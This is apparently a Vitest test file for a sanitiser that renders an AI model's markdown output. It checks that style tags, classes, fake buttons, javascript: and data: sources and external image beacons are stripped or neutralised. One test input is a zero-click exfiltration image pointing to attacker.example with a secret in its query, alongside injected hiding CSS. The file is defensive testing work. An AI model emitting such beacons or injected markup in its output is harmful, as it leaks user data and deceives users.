// @vitest-environment jsdom
import { describe, expect, it } from 'vitest';
import { renderAssistantMarkdown } from './assistantMarkdown';

describe('assistant reading and model markdown boundary', () => {
  it('keeps article text without global CSS, app classes, or embedded controls', () => {
    const html = renderAssistantMarkdown('<p>Article</p><style>.assistant-target{display:none!important}</style><p style="color:red" class="fulltext-backdrop">Visible text</p><button>Fake send</button>');
    expect(html).toContain('Article'); expect(html).toContain('Visible text'); expect(html).toContain('Fake send');
    expect(html).not.toMatch(/<style|style=|class=|<button/);
  });
  it('opens safe web references separately and leaves unresolved files as readable labels', () => {
    const template = document.createElement('template');
    template.innerHTML = renderAssistantMarkdown('[Reference](https://example.com/article) [File](./README.md) [OAuth](/oauth/authorize) [Bad](javascript:alert)');
    const links = template.content.querySelectorAll('a');
    expect(links[0].getAttribute('href')).toBe('https://example.com/article');
    expect(links[0].getAttribute('target')).toBe('_blank'); expect(links[0].getAttribute('rel')).toBe('noopener noreferrer');
    expect(links[1].textContent).toBe('File'); expect(links[1].hasAttribute('href')).toBe(false);
    expect(links[2].textContent).toBe('OAuth'); expect(links[2].hasAttribute('href')).toBe(false);
    expect(links[3].hasAttribute('href')).toBe(false);
  });
  it('prevents zero-click external image beacons while allowing same-origin /api/ and blob: images', () => {
    const template = document.createElement('template');
    template.innerHTML = renderAssistantMarkdown(
      '![Beacon](https://attacker.example/exfil?q=secret) ![SameOrigin](/api/workspaces/files/transfers/x/content) <img src="blob:https://agenthub.local/abc" alt="local" />',
    );
    const images = template.content.querySelectorAll('img');
    const links = template.content.querySelectorAll('a');
    expect(links).toHaveLength(1);
    expect(links[0].getAttribute('href')).toBe('https://attacker.example/exfil?q=secret');
    expect(links[0].getAttribute('target')).toBe('_blank');
    expect(links[0].getAttribute('rel')).toBe('noopener noreferrer');
    expect(links[0].textContent).toBe('Beacon');
    expect(images).toHaveLength(2);
    expect(images[0].getAttribute('src')).toBe('/api/workspaces/files/transfers/x/content');
    expect(images[1].getAttribute('src')).toBe('blob:https://agenthub.local/abc');
  });
  it('strips unsafe image protocols and serves repeated renders from bounded LRU cache', () => {
    const sample = '# Plan\n\n- Step 1\n- Step 2\n\n<img src="javascript:alert(1)" alt="bad" /><img src="data:text/html,boom" alt="data" />[Doc](https://example.com/doc)';
    const first = renderAssistantMarkdown(sample);
    expect(first).not.toMatch(/javascript:|data:/i);
    expect(first).toContain('https://example.com/doc');
    const second = renderAssistantMarkdown(sample);
    expect(second).toBe(first);
    const start = performance.now();
    for (let i = 0; i < 200; i += 1) {
      expect(renderAssistantMarkdown(sample)).toBe(first);
    }
    expect(performance.now() - start).toBeLessThan(150);
  });
});
